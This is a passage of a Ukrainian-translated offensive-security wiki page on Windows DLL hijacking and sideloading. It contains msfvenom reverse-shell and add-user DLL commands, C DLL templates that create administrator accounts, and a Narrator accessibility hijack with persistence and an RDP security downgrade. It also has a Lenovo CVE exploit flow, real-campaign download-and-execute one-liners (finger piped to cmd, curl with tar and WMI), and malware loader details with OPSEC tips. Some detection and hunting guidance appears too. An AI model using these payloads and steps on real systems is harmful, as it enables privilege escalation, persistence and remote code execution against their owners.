- **`<publisherPolicy apply="no"/>`** запобігає перенаправленню на новіші збірки за допомогою політики видавця.<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** робить вибір середовища виконання більш передбачуваним.<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** особливо цікаве, оскільки **CLR вимикає власну видимість через ETW** за допомогою конфігурації, а не через виправлення імплантом `EtwEventWrite` у пам’яті.

Операційна схема, яку спостерігали в нещодавніх кампаніях:
- Етап 1: розміщення `setup.exe`, `setup.exe.config` і локальних збірок.
- Етап 2: копіювання їх до правдоподібної папки **оновлень AppData** , перейменування хоста, наприклад на `update.exe`, і повторний запуск через **заплановане завдання**.
- Етап 3: перевірка контексту виконання (наприклад, очікуваного батьківського процесу `svchost.exe` від Планувальника завдань) перед завантаженням фінальної DLL/експорту RAT.

Ідеї для пошуку:
- Підписані або іншим чином легітимні **виконувані файли .NET** , що запускаються з підозрілими суміжними файлами **`.config`** у розташуваннях, доступних для запису користувачам.
- Файли `.config`, що містять **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`** або **`etwEnable enabled="false"`**.
- Заплановані завдання, що повторно запускають перейменовані виконувані файли оновлення з **`%LOCALAPPDATA%`** або каталогів програми `\bin\update\`.
- Ланцюжки батьківських і дочірніх процесів, у яких заплановане завдання запускає довірений хост .NET, що негайно завантажує сторонні збірки з власного каталогу.

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Винятки щодо порядку пошуку DLL у документації Windows

У документації Windows зазначено певні винятки зі стандартного порядку пошуку DLL:

- Якщо виявлено **DLL з такою самою назвою, як у DLL, уже завантаженої в пам’ять** , система обходить звичайний пошук. Натомість вона перевіряє наявність перенаправлення та маніфесту, а якщо їх немає — використовує DLL, уже завантажену в пам’ять. **У цьому сценарії система не шукає DLL**.
- Якщо DLL розпізнано як **відому DLL** для поточної версії Windows, система використовуватиме свою версію цієї відомої DLL разом з усіма залежними від неї DLL, **не виконуючи пошук**. Розділ реєстру **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** містить список цих відомих DLL.
- Якщо **DLL має залежності**, пошук залежних DLL виконується так, ніби їх указано лише за **іменами модулів**, незалежно від того, чи було початкову DLL знайдено за повним шляхом.

### <span class="translation-source-anchor" id="escalating-privileges"></span>Підвищення привілеїв

**Вимоги**:

- Знайдіть процес, який працює або працюватиме з **іншими привілеями** (горизонтальне або латеральне переміщення) і в якому **відсутня DLL**.
- Переконайтеся, що маєте **дозвіл на запис** у будь-який **каталог** , у якому виконуватиметься **пошук** **DLL**. Це може бути каталог виконуваного файла або каталог у системному шляху пошуку.

Типово такі передумови трапляються рідко: у виконуваних файлах із підвищеними привілеями зазвичай немає відсутніх залежностей DLL, а звичайні користувачі зазвичай не можуть записувати до каталогів системного шляху пошуку. Однак неправильно налаштовані середовища можуть відповідати обом цим умовам.\
Якщо ці вимоги виконано, перегляньте проєкт [UACME](https://github.com/hfiref0x/UACME). Хоча його основна мета — обхід UAC, він містить PoC-експлойти з перехопленням DLL для певних версій Windows, які часто можна адаптувати до знайденого каталогу, доступного для запису.

Зверніть увагу: **перевірити дозволи на папку** можна за допомогою:<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

А **перевірити дозволи для всіх папок у PATH** можна так:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Також можна перевірити імпорт виконуваного файла та експорт DLL за допомогою:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

Повний посібник із того, як **використати перехоплення DLL для підвищення привілеїв** , маючи дозвіл на запис до **папки системного шляху пошуку** , дивіться тут:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>Автоматизовані інструменти

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)перевірить, чи маєте ви дозвіл на запис у будь-яку папку системного PATH.\
Інші корисні автоматизовані інструменти для виявлення цієї вразливості — це **функції PowerSploit**: _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ та _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>Приклад

Якщо ви знайшли сценарій, придатний для експлуатації, одним із найважливіших кроків для успішної експлуатації буде **створення DLL, яка експортує щонайменше всі функції, які виконуваний файл імпортуватиме з неї**. У будь-якому разі, перехоплення DLL стане в пригоді, щоб [підвищити рівень цілісності з Medium до High **(обійшовши UAC)**](../../authentication-credentials-uac-and-efs/index.html#uac) або з[ **High до SYSTEM**](../index.html#from-high-integrity-to-system). Приклад**того, як створити коректну DLL**, можна знайти в цьому дослідженні перехоплення DLL, присвяченому перехопленню DLL для виконання: [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows).\
Крім того, у **наступному розділі** можна знайти кілька **базових прикладів коду DLL** , які можуть стати в пригоді як **шаблони** або для створення **DLL з експортом необов’язкових функцій**.

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**Створення та компіляція DLL**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**Проксіювання DLL**

По суті, **DLL-проксі** — це DLL, здатна **виконувати ваш шкідливий код під час завантаження** , а також **надавати** та **працювати** так, як **очікується** шляхом **переспрямування всіх викликів до справжньої бібліотеки**.

За допомогою інструмента [**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) або [**Spartacus**](https://github.com/Accenture/Spartacus) можна **вказати виконуваний файл і вибрати бібліотеку** , яку потрібно проксіювати, а потім **створити проксі-DLL** , або **вказати DLL** і **створити проксі-DLL**.

### **Meterpreter**

**Отримати зворотну оболонку (x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Отримати Meterpreter (x86):**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Створити користувача (x86, версії для x64 я не бачив):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>Власний варіант

У багатьох випадках скомпільована DLL має **експортувати кожну функцію, імпортовану процесом-жертвою**. Якщо потрібного експорту немає, двійковий файл не зможе його знайти, і експлойт завершиться невдало.

<details>
<summary>Шаблон DLL на C (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>Приклад DLL на C++ зі створенням користувача</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>Альтернативна DLL на C з точкою входу потоку</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>DLL NativeAOT з ініціалізацією, що запускається експортованою функцією

Автономну **спільну бібліотеку .NET NativeAOT** можна використовувати як підсаджену нативну DLL без реалізації явної функції `DllMain`. Експортуйте статичні методи C# за допомогою `[UnmanagedCallersOnly(EntryPoint = "...")]`; коли нативний хост викликає одну з цих згенерованих компілятором точок входу, NativeAOT ініціалізує модуль, а метод `[ModuleInitializer]` виконується перед тілом експортованого методу C#. Для роботи результату не потрібно окремо встановлювати середовище виконання .NET.<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

У DLL мають бути **імена експортованих функцій і сумісні з ABI сигнатури** , які викликає вибраний хост. Мінімальних заглушок може вистачити для запуску ініціалізації, але відсутні експорти можуть завадити завантаженню, а неправильна сигнатура — пошкодити виклик. Перелічіть імпортовані функції хоста й перевірте результат командою `dumpbin /exports payload.dll`, перш ніж перейменовувати вихідний файл на ім’я залежності, яке очікує хост.<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>Мінімальна експортована DLL NativeAOT</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

Налаштуйте проєкт як автономну нативну спільну бібліотеку Windows:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

Помістіть перейменовану DLL поруч зі скопійованим вразливим виконуваним файлом і запустіть хост через шлях виконання коду, який викликає сумісний експорт. Такий підхід з ініціалізатором дає змогу не розміщувати складну роботу безпосередньо в `DllMain`, але передумови для сайдлоадингу не змінюються: завантажувач має розв’язати залежність за іменем, вибрати каталог програми, і не знаходити її раніше через KnownDLLs, уже завантажений модуль, перенаправлення SxS або обмежені прапорці `LOAD_LIBRARY_SEARCH_*`.<sup>[[26]](#references)[[30]](#references)</sup>

Приклади звичайних нативних шаблонів див. у розділі [Нативні корисні навантаження Windows мовою C](../windows-c-payloads.md). Перший етап, завантажений через сайдлоадинг, згодом може виконувати [спустошення процесу](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe), але це окрема техніка впровадження, а не частина розв’язання DLL.

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>Виявлення: завантаження бібліотек із маскуванням DLL

Elastic Defend 9.5.0 доповнює подію завантаження бібліотеки полем `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"`, якщо завантажений файл не має підпису Microsoft, а його ім’я збігається з назвою DLL Windows/системи в кешованому інвентарі Elastic. Це переносить аналіз імен файлів, системного розташування та підпису в сенсор кінцевої точки, тож основний запит EQL можна спростити до такого:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

Розглядайте це збагачення як цінну зачіпку для подальшого аналізу, а не як самостійний доказ. Впевненість зростає, якщо підписаний хост завантажує DLL із власного каталогу, **доступного для запису користувачем** , DLL не має підпису або їй не можна довіряти, а `dll.Ext.relative_file_creation_time` показує, що її створено незадовго до завантаження. Обмежуйте винятки точним поєднанням видавця, процесу-хоста й шляху встановлення; не ігноруйте глобально колізійні імена DLL, оскільки легітимні інсталятори та програми можуть постачати приватні бібліотеки з іменами, схожими на системні.<sup>[[26]](#references)</sup>

На сенсорах без такого збагачення приблизно відтворіть цю поведінку, зіставивши колізійне ім’я DLL із завантаженням не із системного шляху, відсутнім/недовіреним підписом Microsoft і коротким проміжком між створенням файлу та його завантаженням. Для цього потрібен актуальний інвентар імен DLL і вузькі винятки для `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS` та інших схвалених шляхів розгортання.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>Практичний випадок: перехоплення DLL локалізації Narrator OneCore TTS (спеціальні можливості/асистивні технології)

Windows Narrator.exe під час запуску й досі шукає передбачувану DLL локалізації для певної мови, яку можна перехопити для довільного виконання коду та закріплення в системі.<sup>[[7]](#references)</sup>

Основні факти
- Шлях пошуку (поточні збірки): `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US).
- Застарілий шлях (старіші збірки): `%windir%\System32\speech\engine\tts\msttslocenus.dll`.
- Якщо за шляхом OneCore є доступна для запису DLL, контрольована зловмисником, її завантажують і виконується `DllMain(DLL_PROCESS_ATTACH)`. Експорти не потрібні.

Виявлення за допомогою Procmon
- Фільтр: `Process Name is Narrator.exe` і `Operation is Load Image` або `CreateFile`.
- Запустіть Narrator і спостерігайте за спробою завантаження за вказаним вище шляхом.

Мінімальна DLL
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

Тиша для OPSEC
- Наївне перехоплення озвучуватиме/підсвічуватиме інтерфейс. Щоб цього уникнути, під час підключення перелічіть потоки Narrator, відкрийте головний потік (`OpenThread(THREAD_SUSPEND_RESUME)`) і виконайте для нього `SuspendThread`; продовжуйте у власному потоці. Повний код див. у PoC.<sup>[[8]](#references)</sup>

Запуск і закріплення через конфігурацію спеціальних можливостей
- Контекст користувача (HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SYSTEM (HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Після цього запуск Narrator завантажить підкладену DLL. На захищеному робочому столі (екрані входу) натисніть CTRL+WIN+ENTER, щоб запустити Narrator; ваша DLL виконається від імені SYSTEM на захищеному робочому столі.

Виконання від імені SYSTEM через RDP (горизонтальне переміщення)
- Дозвольте класичний рівень безпеки RDP: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- Підключіться до вузла через RDP і на екрані входу натисніть CTRL+WIN+ENTER, щоб запустити Narrator; ваша DLL виконається від імені SYSTEM на захищеному робочому столі.
- Виконання припиняється після закриття сеансу RDP — негайно виконайте ін’єкцію/міграцію.

Власний засіб спеціальних можливостей (BYOA)
- Можна клонувати запис реєстру вбудованого засобу спеціальних можливостей (AT) (наприклад, CursorIndicator), змінити його так, щоб він указував на довільний виконуваний файл/DLL, імпортувати його, а потім задати `configuration` як ім’я цього AT. Це дає змогу запускати довільний код через інфраструктуру спеціальних можливостей.

Примітки
- Для запису в `%windir%\System32` і зміни значень HKLM потрібні права адміністратора.
- Усю логіку корисного навантаження можна розмістити в `DLL_PROCESS_ATTACH`; експортувати функції не потрібно.

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>Розбір випадку: CVE-2025-1729 — підвищення привілеїв за допомогою TPQMAssistant.exe

Цей випадок демонструє **фантомне перехоплення DLL** у TrackPoint Quick Menu від Lenovo (`TPQMAssistant.exe`), зареєстроване як **CVE-2025-1729**.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>Відомості про вразливість

- **Компонент**: `TPQMAssistant.exe`, розташований у `C:\ProgramData\Lenovo\TPQM\Assistant\`.
- **Заплановане завдання**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` запускається щодня о 9:30 від імені користувача, який увійшов у систему.
- **Дозволи на каталог**: доступний для запису для `CREATOR OWNER`, що дає змогу локальним користувачам розміщувати довільні файли.
- **Поведінка пошуку DLL**: спочатку намагається завантажити `hostfxr.dll` з робочого каталогу й записує "NAME NOT FOUND", якщо файл відсутній, що свідчить про пріоритет пошуку в локальному каталозі.

### <span class="translation-source-anchor" id="exploit-implementation"></span>Реалізація експлойта

Зловмисник може розмістити шкідливу заглушку `hostfxr.dll` у тому самому каталозі, скориставшись відсутністю DLL, щоб виконати код у контексті користувача:

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>Схема атаки

1. Як звичайний користувач, скопіюйте `hostfxr.dll` до `C:\ProgramData\Lenovo\TPQM\Assistant\`.
2. Дочекайтеся запуску запланованого завдання о 9:30 ранку в контексті поточного користувача.
3. Якщо під час виконання завдання в системі ввійшов адміністратор, шкідлива DLL запускається в сеансі адміністратора з середнім рівнем цілісності.
4. Застосуйте стандартні методи обходу UAC, щоб підвищити рівень привілеїв із середнього до SYSTEM.

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>Практичний приклад: дропер на основі MSI CustomAction + підміна DLL через підписаний хост (wsc_proxy.exe)

Зловмисники часто поєднують дропери на основі MSI з підміною DLL, щоб виконувати корисне навантаження в довіреному процесі з цифровим підписом.<sup>[[10]](#references)</sup>

Огляд ланцюжка
- Користувач завантажує MSI. Під час установлення через графічний інтерфейс CustomAction непомітно запускає наступний етап, відновлюючи його з вбудованих ресурсів (наприклад, за допомогою LaunchApplication або дії VBScript).
- Дропер записує в ту саму папку легітимний EXE із цифровим підписом і шкідливу DLL (приклад пари: підписаний Avast файл wsc_proxy.exe і контрольований зловмисником wsc.dll).
- Коли запускається підписаний EXE, порядок пошуку DLL у Windows спочатку завантажує wsc.dll із робочої папки, виконуючи код зловмисника в дочірньому процесі з цифровим підписом (ATT&CK T1574.001).

Аналіз MSI (на що звернути увагу)
- Таблиця CustomAction:
  - Шукайте записи, що запускають виконувані файли або VBScript. Підозрілий приклад: LaunchApplication запускає вбудований файл у фоновому режимі.
  - В Orca (Microsoft Orca.exe) перевірте таблиці CustomAction, InstallExecuteSequence і Binary.
- Вбудовані/розділені корисні навантаження у CAB-файлі MSI:
  - Адміністративне розпакування: msiexec /a package.msi /qb TARGETDIR=C:\out
  - Або скористайтеся lessmsi: lessmsi x package.msi C:\out
  - Шукайте кілька невеликих фрагментів, які об’єднуються та розшифровуються дією CustomAction на основі VBScript. Типовий процес:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

Практична підміна DLL через wsc_proxy.exe
- Помістіть ці два файли в одну папку:
  - wsc_proxy.exe: легітимний хост із цифровим підписом (Avast). Процес намагається завантажити файл wsc.dll за його назвою з власної папки.
  - wsc.dll: DLL зловмисника. Якщо спеціальні експорти не потрібні, достатньо DllMain; інакше створіть проксі-DLL і перенаправте потрібні експорти до справжньої бібліотеки, одночасно виконуючи корисне навантаження в DllMain.
- Створіть мінімальне корисне навантаження DLL:

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- Якщо потрібні експорти, скористайтеся фреймворком проксіювання (наприклад, DLLirant/Spartacus), щоб згенерувати DLL-перенаправлювач, який також виконує ваше корисне навантаження.

- Ця техніка спирається на розв’язання імен DLL головним виконуваним файлом. Якщо головний файл використовує абсолютні шляхи або безпечні прапорці завантаження (наприклад, LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories), перехоплення може не спрацювати.
- KnownDLLs, SxS і переспрямовані експорти можуть впливати на пріоритетність і їх потрібно враховувати під час вибору головного виконуваного файла та набору експортів.

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>Підписані тріади + зашифровані корисні навантаження (приклад ShadowPad)

Check Point описала, як Ink Dragon розгортає ShadowPad за допомогою **тріади з трьох файлів** , маскуючись під легітимне програмне забезпечення та зберігаючи основне корисне навантаження зашифрованим на диску:<sup>[[12]](#references)</sup>

1. **Підписаний головний EXE-файл** – зловмисники використовують файли таких постачальників, як AMD, Realtek або NVIDIA (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`). Зловмисники перейменовують виконуваний файл так, щоб він скидався на бінарний файл Windows (наприклад, `conhost.exe`), але підпис Authenticode залишається дійсним.
2. **Шкідлива DLL-завантажувач** – розміщується поруч із EXE-файлом під очікуваною назвою (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`). Зазвичай це бінарний файл MFC, обфускований за допомогою фреймворку ScatterBrain; його єдине завдання – знайти зашифрований блок даних, розшифрувати його та відобразити ShadowPad у пам’ять рефлексивним способом.
3. **Зашифрований блок корисного навантаження** – часто зберігається як `<name>.tmp` у тому самому каталозі. Після відображення розшифрованого корисного навантаження в пам’ять завантажувач видаляє TMP-файл, щоб знищити криміналістичні докази.

Нотатки про методи:

* Перейменування підписаного EXE-файла (зі збереженням початкового `OriginalFileName` у PE-заголовку) дає змогу маскувати його під бінарний файл Windows і водночас зберігати підпис постачальника. Тож відтворюйте звичку Ink Dragon розміщувати бінарні файли, схожі на `conhost.exe`, які насправді є утилітами AMD/NVIDIA.
* Оскільки виконуваний файл залишається довіреним, більшості засобів контролю списків дозволених програм достатньо, щоб поруч із ним лежала ваша шкідлива DLL. Зосередьтеся на налаштуванні DLL-завантажувача; підписаний батьківський процес зазвичай можна запускати без змін.
* Дешифратор ShadowPad очікує, що TMP-блок даних буде поруч із завантажувачем і матиме дозвіл на запис, щоб після відображення в пам’ять можна було обнулити файл. Залиште каталог доступним для запису, доки корисне навантаження не завантажиться; після цього TMP-файл можна безпечно видалити для забезпечення OPSEC.

## <span class="translation-source-anchor" id="payload-embedded-in-a-modified-side-loading-host"></span>Корисне навантаження, вбудоване в модифікований виконуваний файл для сайдлоадингу

На відміну від схеми сайдлоадингу з окремим зашифрованим двійковим файлом, цей варіант зберігає XOR-зашифрований шелкод **усередині модифікованого виконуваного файла**. Коли виконуваний файл завантажує DLL-завантажувач із тієї самої теки, DLL зчитує й розшифровує вбудований етап, а потім запускає його в пам’яті. Потрібні обидва файли: заміна модифікованого виконуваного файла незміненою копією видаляє вбудований етап. Не припускайте, що хост зберігає початковий цифровий підпис або хеш.<sup>[[37]](#references)</sup>

## <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>Ланцюжок із LOLBAS-стейджером і завантаженням DLL з архіву (finger → tar/curl → WMI)

Оператори поєднують підвантаження DLL з LOLBAS, щоб єдиним створеним ними артефактом на диску була шкідлива DLL поруч із довіреним EXE-файлом:<sup>[[1]](#references)</sup>

- **Завантажувач віддалених команд (Finger):** Прихований PowerShell запускає `cmd.exe /c`, отримує команди із сервера Finger і передає їх у канал до `cmd`:

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` отримує текст через TCP/79; `| cmd` виконує відповідь сервера, що дає змогу операторам змінювати другу стадію на сервері.

- **Вбудоване завантаження й розпакування:** Завантажте архів із нешкідливим розширенням, розпакуйте його та розмістіть цільовий файл для підвантаження й DLL у випадковій папці `%LocalAppData%`:

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` приховує перебіг виконання та переходить за перенаправленнями; `tar -xf` використовує вбудовану в Windows утиліту tar.

- **Запуск через WMI/CIM:** Запустіть EXE-файл через WMI, щоб телеметрія показувала процес, створений CIM, під час завантаження розміщеної поруч DLL:

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - Працює з бінарними файлами, які віддають перевагу локальним DLL (наприклад, `intelbq.exe`, `nearby_share.exe`); корисне навантаження (наприклад, Remcos) запускається під довіреною назвою.

- **Пошук загроз:** Створюйте сповіщення про `forfiles`, коли параметри `/p`, `/m` і `/c` з’являються разом; поза адміністративними сценаріями це трапляється рідко.


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>Приклад: дропер NSIS + підвантаження DLL майстром надсилання Bitdefender (Chrysalis)

Під час нещодавнього вторгнення Lotus Blossom зловмисники використали довірений ланцюжок оновлення для доставки дропера, упакованого NSIS, який розміщував DLL для підвантаження, а також корисні навантаження, що повністю виконувалися в пам’яті.<sup>[[13]](#references)</sup>

Схема методів
- `update.exe` (NSIS) створює `%AppData%\Bluetooth`, позначає її як **ПРИХОВАНУ**, розміщує перейменований файл Bitdefender Submission Wizard `BluetoothService.exe`, шкідливий файл `log.dll` і зашифрований блок `BluetoothService`, а потім запускає EXE-файл.
- Хостовий EXE імпортує `log.dll` і викликає `LogInit`/`LogWrite`. `LogInit` завантажує blob через mmap; `LogWrite` розшифровує його за допомогою власного потокового шифру на основі LCG (константи **0x19660D** / **0x3C6EF35F**, матеріал ключа отримується з попереднього хешу), перезаписує буфер незашифрованим шелл-кодом, звільняє тимчасові дані й передає йому керування.
- Щоб уникнути IAT, завантажувач знаходить API, хешуючи назви експортів за допомогою **базового значення FNV-1a 0x811C9DC5 + простого числа 0x1000193**, а потім застосовує лавинне перемішування в стилі Murmur (**0x85EBCA6B**) і порівнює результат із цільовими хешами із сіллю.

Основний шелл-код (Chrysalis)
- Розшифровує головний модуль, схожий на PE, повторюючи додавання/XOR/віднімання з ключем `gQ2JR&9;` у п’ять проходів, а потім динамічно завантажує `Kernel32.dll` → `GetProcAddress`, щоб завершити розв’язання імпортів.
- Під час виконання відновлює рядки назв DLL за допомогою побайтних перетворень із циклічним зсувом/XOR, а потім завантажує `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32`.
- Використовує другий резолвер, який проходить ланцюжок **PEB → InMemoryOrderModuleList**, розбирає таблицю експорту блоками по 4 байти із перемішуванням у стилі Murmur і звертається до `GetProcAddress` лише тоді, коли хеш не знайдено.

Вбудована конфігурація та C2
- Конфігурація міститься у скинутому файлі `BluetoothService` за **зміщенням 0x30808** (розмір **0x980**) і розшифровується RC4 із ключем `qwhvb^435h&*7`, що відкриває URL-адресу C2 і User-Agent.
- Маяки формують профіль хоста з роздільниками-крапками, додають на початок тег `4Q`, а потім шифрують RC4 із ключем `vAuig34%^325hGV` перед викликом `HttpSendRequestA` через HTTPS. Відповіді розшифровуються RC4 і обробляються через перемикач тегів (`4T` шелл, `4V` виконання процесу, `4W/4X` запис файлу, `4Y` читання/виведення даних, `4\\` видалення, `4` перелік дисків/файлів і передавання частинами).
- Режим виконання визначається аргументами командного рядка: без аргументів — встановлює механізм закріплення (службу/ключ Run), що вказує на `-i`; `-i` повторно запускає себе з `-k`; `-k` пропускає встановлення й запускає корисне навантаження.

Зафіксовано альтернативний завантажувач
- Під час тієї самої атаки було скинуто Tiny C Compiler і виконано `svchost.exe -nostdlib -run conf.c` з каталогу `C:\ProgramData\USOShared\`, поруч із ним розміщувався `libtcc.dll`. Наданий зловмисником вихідний код C містив шелл-код, який компілювався та виконувався в пам’яті, не записуючи PE-файл на диск. Відтворіть це за допомогою:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- Цей етап компіляції та запуску на основі TCC імпортував `Wininet.dll` під час виконання й завантажував шелл-код другого етапу з жорстко заданої URL-адреси, забезпечуючи гнучкий завантажувач, замаскований під запуск компілятора.

